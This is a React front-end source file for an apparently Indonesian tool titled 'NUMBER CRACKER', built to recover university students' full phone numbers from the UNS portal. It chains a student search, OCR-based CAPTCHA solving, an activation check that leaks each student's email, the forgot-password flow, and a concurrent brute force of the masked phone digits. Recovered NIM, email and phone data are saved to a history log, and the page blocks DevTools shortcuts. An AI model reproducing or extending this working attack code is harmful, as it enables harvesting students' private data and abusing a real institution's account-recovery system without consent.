import { useState, useEffect, useLayoutEffect, useRef } from 'react';
import gsap from 'gsap';
import './index.css';
import SearchStep from './components/SearchStep';
import ActivationStep from './components/ActivationStep';
import ForgotPasswordStep from './components/ForgotPasswordStep';
import BruteforceStep from './components/BruteforceStep';
import AdminPage from './components/AdminPage';
import { fetchSession, searchStudents, checkActivation, submitForgotPassword, verifyPin, saveSearchHistory, trackPageVisit } from './utils/apiHelpers';
import { solveCaptcha, preprocessImage } from './utils/ocrHelper';

const STEPS = [
  { id: 1, code: '01', label: 'TARGET' },
  { id: 2, code: '02', label: 'AKTIVASI' },
  { id: 3, code: '03', label: 'VERIF' },
  { id: 4, code: '04', label: 'CRACK' },
];

function App() {
  const [searchQuery, setSearchQuery] = useState('');
  const [loading, setLoading] = useState(false);
  const [searchResults, setSearchResults] = useState([]);
  const [selectedStudent, setSelectedStudent] = useState(null);
  const [step, setStep] = useState(1);

  const [sessionLoading, setSessionLoading] = useState(false);
  const [csrfToken, setCsrfToken] = useState('');
  const [captcha, setCaptcha] = useState('');
  const [captchaImage, setCaptchaImage] = useState(null);
  const [isSolvingCaptcha, setIsSolvingCaptcha] = useState(false);

  const [activationResult, setActivationResult] = useState(null);
  const [activationLoading, setActivationLoading] = useState(false);

  const [emailForForgot, setEmailForForgot] = useState('');
  const [forgotLoading, setForgotLoading] = useState(false);
  const [forgotResult, setForgotResult] = useState(null);

  const [bruteForceLoading, setBruteForceLoading] = useState(false);
  const [progress, setProgress] = useState(0);
  const [foundPin, setFoundPin] = useState(null);
  const [fullPhoneNumber, setFullPhoneNumber] = useState(null);
  const [maskedPhonePrefix, setMaskedPhonePrefix] = useState(null);

  const [error, setError] = useState(null);
  const [isAdminRoute, setIsAdminRoute] = useState(() => window.location.pathname === '/admin');

  const rootRef = useRef(null);
  const cardRef = useRef(null);
  const headerRef = useRef(null);
  const stepContentRef = useRef(null);
  const visitTrackedRef = useRef(false);

  useEffect(() => {
    if (!isAdminRoute && !visitTrackedRef.current) {
      visitTrackedRef.current = true;
      trackPageVisit(window.location.pathname).catch(() => {});
    }
  }, [isAdminRoute]);

  useEffect(() => {
    const onPopState = () => {
      setIsAdminRoute(window.location.pathname === '/admin');
    };
    window.addEventListener('popstate', onPopState);
    return () => window.removeEventListener('popstate', onPopState);
  }, []);

  // Initial GSAP Entrance (static card, no 3D tilt or background)
  useLayoutEffect(() => {
    if (isAdminRoute || !cardRef.current) return;
    const ctx = gsap.context(() => {
      const tl = gsap.timeline({ defaults: { ease: 'power3.out' } });

      tl.fromTo(
        cardRef.current,
        { opacity: 0, y: 16 },
        { opacity: 1, y: 0, duration: 0.45 }
      )
        .fromTo(
          '.split-char',
          { opacity: 0, y: 8 },
          { opacity: 1, y: 0, duration: 0.35, stagger: 0.015 },
          '-=0.25'
        )
        .fromTo(
          '.stepper-item',
          { opacity: 0, y: 6 },
          { opacity: 1, y: 0, duration: 0.3, stagger: 0.04 },
          '-=0.2'
        );
    }, rootRef);

    return () => ctx.revert();
  }, [isAdminRoute]);

  // GSAP Step Transition Animation
  useLayoutEffect(() => {
    if (!stepContentRef.current) return;
    const ctx = gsap.context(() => {
      gsap.fromTo(
        stepContentRef.current,
        { opacity: 0, y: 12 },
        { opacity: 1, y: 0, duration: 0.35, ease: 'power2.out' }
      );
    }, stepContentRef);

    return () => ctx.revert();
  }, [step]);

  // Disable right-click and common DevTools keyboard shortcuts
  useEffect(() => {
    const handleContextMenu = (e) => {
      e.preventDefault();
    };

    const handleKeyDown = (e) => {
      const key = e.key?.toUpperCase();
      const isCtrlOrMeta = e.ctrlKey || e.metaKey;

      if (
        e.key === 'F12' ||
        (isCtrlOrMeta && e.shiftKey && ['I', 'J', 'C', 'K'].includes(key)) ||
        (e.metaKey && e.altKey && ['I', 'J', 'C', 'U'].includes(key)) ||
        (isCtrlOrMeta && key === 'U')
      ) {
        e.preventDefault();
        e.stopPropagation();
      }
    };

    document.addEventListener('contextmenu', handleContextMenu);
    window.addEventListener('keydown', handleKeyDown, true);

    return () => {
      document.removeEventListener('contextmenu', handleContextMenu);
      window.removeEventListener('keydown', handleKeyDown, true);
    };
  }, []);

  useEffect(() => {
    const solve = async () => {
      if (captchaImage && (step === 2 || step === 3)) {
        setIsSolvingCaptcha(true);
        try {
          const img = new Image();
          img.crossOrigin = "anonymous";
          img.src = captchaImage;

          await new Promise((resolve, reject) => {
            img.onload = resolve;
            img.onerror = reject;
          });

          const processedDataUrl = preprocessImage(img);
          const solved = await solveCaptcha(processedDataUrl);
          if (solved) {
            setCaptcha(solved.toLowerCase());
          }
        } catch (err) {
          console.error("Auto-solve failed", err);
        } finally {
          setIsSolvingCaptcha(false);
        }
      }
    };
    solve();
  }, [captchaImage, step]);

  const resetState = () => {
    setCsrfToken('');
    setCaptcha('');
    setCaptchaImage('');
    setActivationResult(null);
    setForgotResult(null);
    setProgress(0);
    setFoundPin(null);
    setFullPhoneNumber(null);
    setMaskedPhonePrefix(null);
    setError(null);
    setIsSolvingCaptcha(false);
  };

  const loadSession = async (url = '/uns-site/site') => {
    try {
      setSessionLoading(true);
      setError(null);
      const { token, captchaImage } = await fetchSession(url);
      setCsrfToken(token || '');
      setCaptchaImage(captchaImage);
    } catch (err) {
      console.error("Failed to fetch session", err);
      setError("Gagal memuat sesi dari server UNS.");
    } finally {
      setSessionLoading(false);
    }
  };

  const handleSearch = async (e) => {
    e.preventDefault();
    if (!searchQuery.trim()) return;

    setLoading(true);
    setSearchResults([]);
    setSelectedStudent(null);
    resetState();
    setStep(1);

    try {
      const results = await searchStudents(searchQuery);
      setSearchResults(results);
    } catch (err) {
      console.error(err);
      setError(err.message || 'Gagal mencari data mahasiswa. Coba lagi.');
    } finally {
      setLoading(false);
    }
  };

  const handleSelectStudent = (student) => {
    setSelectedStudent(student);
    resetState();
    setStep(2);
    loadSession('/uns-site/site');
  };

  const handleCheckActivation = async (e) => {
    e.preventDefault();
    if (!selectedStudent) return;

    setActivationLoading(true);
    setActivationResult(null);
    setError(null);

    try {
      const result = await checkActivation(csrfToken, selectedStudent.nim, captcha);

      if (result.success && result.email) {
        setEmailForForgot(result.email);
        prepareForgotPassword();
      } else {
        setActivationResult(result);
        setCaptcha('');
        loadSession('/uns-site/site');
      }
    } catch (err) {
      console.error(err);
      setError('Gagal mengecek aktivasi.');
      setCaptcha('');
      loadSession('/uns-site/site');
    } finally {
      setActivationLoading(false);
    }
  };

  const prepareForgotPassword = () => {
    setStep(3);
    setCaptcha('');
    setCsrfToken('');
    loadSession('/uns-site/site/lupaPassword');
  };

  const handleForgotPassword = async (e) => {
    e.preventDefault();
    setForgotLoading(true);
    setError(null);

    try {
      const result = await submitForgotPassword(csrfToken, emailForForgot, captcha);

      if (result.success) {
        setStep(4);
        if (result.token) setCsrfToken(result.token);
        if (result.phonePrefix) setMaskedPhonePrefix(result.phonePrefix);
      } else {
        setError("Gagal: " + result.message);
        setCaptcha('');
        loadSession('/uns-site/site/lupaPassword');
      }
    } catch (err) {
      console.error(err);
      setError("Error submitting forgot password.");
      setCaptcha('');
      loadSession('/uns-site/site/lupaPassword');
    } finally {
      setForgotLoading(false);
    }
  };

  const startBruteForce = async () => {
    if (!csrfToken) {
      setError("CSRF Token hilang.");
      return;
    }

    if (!maskedPhonePrefix) {
      setError("Prefix nomor HP tidak ditemukan. Coba refresh step ini.");
      return;
    }

    setBruteForceLoading(true);
    setFoundPin(null);
    setFullPhoneNumber(null);
    setProgress(0);

    const BATCH_SIZE = 200;
    let isFound = false;

    const visualInterval = setInterval(() => {
      setProgress(old => {
        if (isFound) return 1000;
        const increment = Math.random() < 0.5 ? 1 : 2;
        const next = old + increment;
        return next > 950 ? 950 : next;
      });
    }, 200);

    const checkPin = async (pin) => {
      if (isFound) return;
      try {
        const result = await verifyPin(csrfToken, pin);
        if (result) {
          const resolvedPhone = maskedPhonePrefix + pin;
          isFound = true;
          setFoundPin(pin);
          setFullPhoneNumber(resolvedPhone);
          clearInterval(visualInterval);
          setProgress(1000);
          saveSearchHistory({
            nim: selectedStudent?.nim || '-',
            email: emailForForgot || '-',
            phoneNumber: resolvedPhone
          }).catch(() => {});
          throw new Error("FOUND");
        }
      } catch (err) {
        if (err.message === "FOUND") throw err;
      }
    };

    try {
      for (let i = 0; i < 1000; i += BATCH_SIZE) {
        if (isFound) break;

        const promises = [];
        for (let j = 0; j < BATCH_SIZE && (i + j) < 1000; j++) {
          if (isFound) break;
          const pin = (i + j).toString().padStart(3, '0');
          promises.push(checkPin(pin));
        }

        await Promise.all(promises);
      }
    } catch (e) {
      if (e.message !== "FOUND") {
        console.error(e);
      }
    }

    clearInterval(visualInterval);
    if (!isFound) setProgress(1000);
    setBruteForceLoading(false);
  };

  if (isAdminRoute) {
    return (
      <AdminPage
        onBack={() => {
          window.history.pushState({}, '', '/');
          setIsAdminRoute(false);
        }}
      />
    );
  }

  return (
    <div ref={rootRef}>
      <div className="container">
        <div className="glass-panel" ref={cardRef}>
          <div className="hud-corner hud-corner-tl" />
          <div className="hud-corner hud-corner-tr" />
          <div className="hud-corner hud-corner-bl" />
          <div className="hud-corner hud-corner-br" />

          <div ref={headerRef} style={{ textAlign: 'center', marginBottom: '2rem' }}>
            <h1 style={{
              fontSize: '1.9rem',
              lineHeight: 1.15,
              color: '#ffffff',
              marginBottom: '0.45rem'
            }}>
              {'NUMBER '.split('').map((ch, i) => (
                <span key={`n-${i}`} className="split-char">{ch === ' ' ? '\u00A0' : ch}</span>
              ))}
              <span style={{ fontWeight: 300, color: 'var(--text-secondary)' }}>
                {'CRACKER'.split('').map((ch, i) => (
                  <span key={`c-${i}`} className="split-char">{ch}</span>
                ))}
              </span>
            </h1>
            <p style={{
              color: 'var(--text-secondary)',
              fontSize: '0.85rem',
              margin: 0,
              letterSpacing: '0.02em'
            }}>
              Sistem Crack Nomor HP Mahasiswa
            </p>
          </div>

          <div className="stepper-track">
            {STEPS.map((item) => {
              const isActive = step === item.id;
              const isCompleted = step > item.id;
              return (
                <div
                  key={item.id}
                  className={`stepper-item ${isActive ? 'active' : ''} ${isCompleted ? 'completed' : ''}`}
                >
                  <span style={{ opacity: isActive ? 0.7 : 0.5 }}>{item.code}</span>
                  <span>{item.label}</span>
                </div>
              );
            })}
          </div>

          <div ref={stepContentRef}>
            {step === 1 && (
              <SearchStep
                searchQuery={searchQuery}
                setSearchQuery={setSearchQuery}
                loading={loading}
                searchResults={searchResults}
                error={error}
                onSearch={handleSearch}
                onSelectStudent={handleSelectStudent}
              />
            )}

            {step === 2 && selectedStudent && (
              <ActivationStep
                selectedStudent={selectedStudent}
                csrfToken={csrfToken}
                captcha={captcha}
                setCaptcha={setCaptcha}
                captchaImage={captchaImage}
                activationLoading={activationLoading}
                activationResult={activationResult}
                isSolvingCaptcha={isSolvingCaptcha}
                onBack={() => setStep(1)}
                onRefreshSession={() => loadSession('/uns-site/site')}
                onSubmit={handleCheckActivation}
              />
            )}

            {step === 3 && (
              <ForgotPasswordStep
                emailForForgot={emailForForgot}
                csrfToken={csrfToken}
                captcha={captcha}
                setCaptcha={setCaptcha}
                captchaImage={captchaImage}
                forgotLoading={forgotLoading}
                error={error}
                isSolvingCaptcha={isSolvingCaptcha}
                onRefreshSession={() => loadSession('/uns-site/site/lupaPassword')}
                onSubmit={handleForgotPassword}
              />
            )}

            {step === 4 && (
              <BruteforceStep
                maskedPhonePrefix={maskedPhonePrefix}
                bruteForceLoading={bruteForceLoading}
                progress={progress}
                foundPin={foundPin}
                fullPhoneNumber={fullPhoneNumber}
                onStart={startBruteForce}
              />
            )}
          </div>
        </div>

        <div style={{
          textAlign: 'center',
          marginTop: '1.5rem',
          fontSize: '0.68rem',
          color: 'var(--text-muted)',
          fontFamily: 'var(--font-mono)',
          letterSpacing: '0.1em'
        }}>
          [ SYSTEM_C: ENCRYPTED_CONNECTION ]
        </div>
      </div>
    </div>
  );
}

export default App;
